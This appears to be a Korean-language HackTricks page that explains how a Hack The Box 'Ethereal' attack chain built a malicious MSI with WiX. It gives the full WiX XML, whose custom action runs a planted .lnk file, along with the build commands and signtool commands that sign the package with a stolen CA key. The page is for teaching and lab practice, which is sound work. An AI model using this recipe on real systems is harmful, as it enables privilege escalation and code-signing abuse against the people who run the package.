# <span class="translation-source-anchor" id="creating-a-custom-action-msi-with-wix"></span>WiX로 사용자 지정 작업 MSI 만들기

{{#include ../../banners/hacktricks-training.md}}

이 과거 Hack The Box 공격 체인에서는 WiX Toolset v3를 사용해 이전에 심어 둔 `.lnk` 파일을 실행하는 MSI를 만들었습니다. **MSI가 자동으로 높은 권한을 얻는 것은 아닙니다**: 실행 권한은 Windows Installer 정책, 사용자 지정 작업의 속성, 그리고 설치를 수행하는 사용자에 따라 결정됩니다. 인용된 시나리오에서 공격자는 신뢰할 수 있는 서명 CA도 탈취하고, 다른 사용자가 감시하는 폴더에 서명된 MSI를 두었습니다.<sup>[[1]](#references)[[3]](#references)</sup>

WiX MSI 사용 예제를 포괄적으로 이해하려면 [이 페이지](https://www.codeproject.com/Tips/105638/A-quick-introduction-Create-an-MSI-installer-with)를 참조하세요. 여기에서 WiX MSI 사용을 보여 주는 다양한 예제를 확인할 수 있습니다.<sup>[[2]](#references)</sup>

MSI는 `C:\Users\Public\Desktop\Shortcuts\rick.lnk`를 실행합니다. 원본 WiX v3 XML은 아래에 보존되어 있습니다.<sup>[[1]](#references)</sup>

```html
<?xml version="1.0"?>
<Wix xmlns="http://schemas.microsoft.com/wix/2006/wi">
<Product Id="*" UpgradeCode="12345678-1234-1234-1234-111111111111" Name="Example Product Name"
Version="0.0.1" Manufacturer="@_xpn_" Language="1033">
<Package InstallerVersion="200" Compressed="yes" Comments="Windows Installer Package"/>
<Media Id="1" Cabinet="product.cab" EmbedCab="yes"/>
<Directory Id="TARGETDIR" Name="SourceDir">
<Directory Id="ProgramFilesFolder">
<Directory Id="INSTALLLOCATION" Name="Example">
<Component Id="ApplicationFiles" Guid="12345678-1234-1234-1234-222222222222">
</Component>
</Directory>
</Directory>
</Directory>
<Feature Id="DefaultFeature" Level="1">
<ComponentRef Id="ApplicationFiles"/>
</Feature>
<Property Id="cmdline">cmd.exe /C "c:\users\public\desktop\shortcuts\rick.lnk"</Property>
<CustomAction Id="Stage1" Execute="deferred" Directory="TARGETDIR" ExeCommand='[cmdline]' Return="ignore"
Impersonate="yes"/>
<CustomAction Id="Stage2" Execute="deferred" Script="vbscript" Return="check">
fail_here
</CustomAction>
<InstallExecuteSequence>
<Custom Action="Stage1" After="InstallInitialize"></Custom>
<Custom Action="Stage2" Before="InstallFiles"></Custom>
</InstallExecuteSequence>
</Product>
</Wix>
```

`InstallerVersion`은 필요한 최소 Windows Installer 버전을 선언하고, `Compressed="yes"`는 패키지가 압축되었음을 나타냅니다. `Stage1`은 지연 실행되지만 `Impersonate="yes"`로 설정되어 있으므로 설치를 수행하는 사용자의 가장 토큰으로 실행됩니다. 이 시나리오에서 권한이 높아진 것은 나중에 MSI를 연 권한 있는 사용자 때문이지, 해당 속성이 마법처럼 SYSTEM 권한을 부여했기 때문이 아닙니다.<sup>[[3]](#references)</sup>

`candle.exe`로 소스를 WiX 개체로 컴파일합니다.<sup>[[1]](#references)</sup>

```
candle.exe -out C:\tmp\wix.wixobj C:\tmp\Ethereal\msi.xml
```

`light.exe`로 해당 개체를 MSI로 링크합니다.<sup>[[1]](#references)</sup>

```
light.exe -out C:\tmp\Ethereal\rick.msi C:\tmp\wix.wixobj
```

### <span class="translation-source-anchor" id="signing-step-used-in-the-original-chain"></span>원래 공격 체인에서 사용한 서명 단계

대상 워크플로는 손상된 내부 CA로 서명된 패키지를 허용했습니다. 보고서에서는 복구한 `MyCA.cer`/`MyCA.pvk`에서 서명 인증서를 추출하고, PFX를 만든 뒤 MSI에 서명했습니다.<sup>[[1]](#references)</sup>

```powershell
makecert.exe -n "CN=Ethereal" -pe -cy end `
  -ic C:\tmp\MyCA.cer -iv C:\tmp\MyCA.pvk -sky signature `
  -sv C:\tmp\rick.pvk C:\tmp\rick.cer
pvk2pfx.exe -pvk C:\tmp\rick.pvk -spc C:\tmp\rick.cer -pfx C:\tmp\rick.pfx
signtool.exe sign /f C:\tmp\rick.pfx C:\tmp\Ethereal\rick.msi
```

그런 다음 공격자는 서명된 패키지를 `D:\DEV\MSIs`에 두고 권한 있는 워크플로 또는 사용자가 실행하기를 기다렸습니다. 이 기법을 적용할 때는 이 전제 조건을 유지해야 합니다. 권한 상승 설치 경로, `AlwaysInstallElevated`와 같은 안전하지 않은 정책, 또는 권한 있는 피해자가 없다면 이 패키지는 현재 사용자의 권한으로만 실행됩니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Hack The Box - Ethereal: 악성 msi 만들기 및 루트 권한 획득 - 0xRick의 블로그](https://0xrick.github.io/hack-the-box/ethereal/#Creating-Malicious-msi-and-getting-root)
- [2] [빠른 소개: WiX로 MSI 설치 프로그램 만들기 - CodeProject](https://www.codeproject.com/Tips/105638/A-quick-introduction-Create-an-MSI-installer-with) ([wixtools](http://wixtoolset.org)도 참조)
- [3] [Microsoft Learn — 지연 실행 사용자 지정 작업(`Impersonate`)](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-in-script-execution-options)

{{#include ../../banners/hacktricks-training.md}}
